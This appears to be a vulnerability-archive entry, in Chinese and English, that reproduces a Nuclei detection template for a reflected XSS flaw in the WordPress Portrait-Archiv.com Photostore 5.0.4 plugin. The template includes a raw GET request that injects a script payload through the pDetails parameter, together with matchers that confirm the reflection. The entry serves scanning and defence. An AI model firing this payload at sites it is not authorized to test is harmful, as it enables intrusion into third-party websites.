---
title: 'wp-portrait-archiv-xss: WordPress Portrait-Archiv.com Photostore 5.0.4 - Reflected Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Portrait-Archiv.com Photostore
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-portrait-archiv-xss.yaml
biupoc_url: https://poc.biu.life/ti/HRQ9XB2MvaAAwrIYrw8apHEw63mmgFmGvrhNMRFp2P0FJtSMgQzIOM-TAF3NWKNMp4ZciWy8R2FrxUc-HrqnCZcejbCM9l-dXLbhzX6cCVDa0l2S0bZTml_OYPDBlYgTkd8z3XsPDnbvYLdGtJv0qA
references:
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-portrait-archiv-com-photostore-cross-site-scripting-3-1/
- https://packetstorm.news/files/id/154343/
- https://packetstormsecurity.com/files/154343/WordPress-Portrait-Archiv.com-Photostore-5.0.4-Reflected-Cross-Site-Scripting.html
- https://www.scribd.com/document/750003702/nykaa
---

# wp-portrait-archiv-xss: WordPress Portrait-Archiv.com Photostore 5.0.4 - Reflected Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HRQ9XB2MvaAAwrIYrw8apHEw63mmgFmGvrhNMRFp2P0FJtSMgQzIOM-TAF3NWKNMp4ZciWy8R2FrxUc-HrqnCZcejbCM9l-dXLbhzX6cCVDa0l2S0bZTml_OYPDBlYgTkd8z3XsPDnbvYLdGtJv0qA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Portrait-Archiv.com Photostore
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The 'pDetails' GET parameter from the js/imageDetails.php was vulnerable to an unauthenticated reflected XSS attack.

## PoC

```yaml
id: wp-portrait-archiv-xss

info:
  name: WordPress Portrait-Archiv.com Photostore 5.0.4 - Reflected Cross Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    The 'pDetails' GET parameter from the js/imageDetails.php was vulnerable to an unauthenticated reflected XSS attack.
  reference:
    - https://wpscan.com/vulnerability/c6a8757e-41ef-4c20-8c7d-97b57d56fe0e
    - https://wordpress.org/plugins/portrait-archiv-shop/
    - https://packetstormsecurity.com/files/154343/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/wp-content/plugins/portrait-archiv-shop/"
  tags: wpscan,packetstorm,wordpress,wp-plugin,wp,portrait-archiv-shop,xss,vuln

http:
  - raw:
      - |
        GET /wp-content/plugins/portrait-archiv-shop/js/imageDetails.php?pDetails=);});%3C/script%3E%3Cscript%3Ealert(document.location)%3C/script%3E HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "</script><script>alert(document.location)</script>") && contains(body, "showImageDetail")'
        condition: and
# digest: 490a00463044022060a68ade5d050488df40a9380e41402cd8fc63bfc0d848b326278ed7fda90dcf02207da530fec84a0b7a79b07944eacc239ec04b09565953139d836a171f3ed9ee63:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-portrait-archiv-xss-wordpress-portrait-archiv-com-photostore-5-0-4-reflected-cross-site.yaml`](../../pocs/2025/2025_wp-portrait-archiv-xss-wordpress-portrait-archiv-com-photostore-5-0-4-reflected-cross-site.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-portrait-archiv-xss.yaml
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-portrait-archiv-com-photostore-cross-site-scripting-3-1/
- https://packetstorm.news/files/id/154343/
- https://packetstormsecurity.com/files/154343/WordPress-Portrait-Archiv.com-Photostore-5.0.4-Reflected-Cross-Site-Scripting.html
- https://www.scribd.com/document/750003702/nykaa
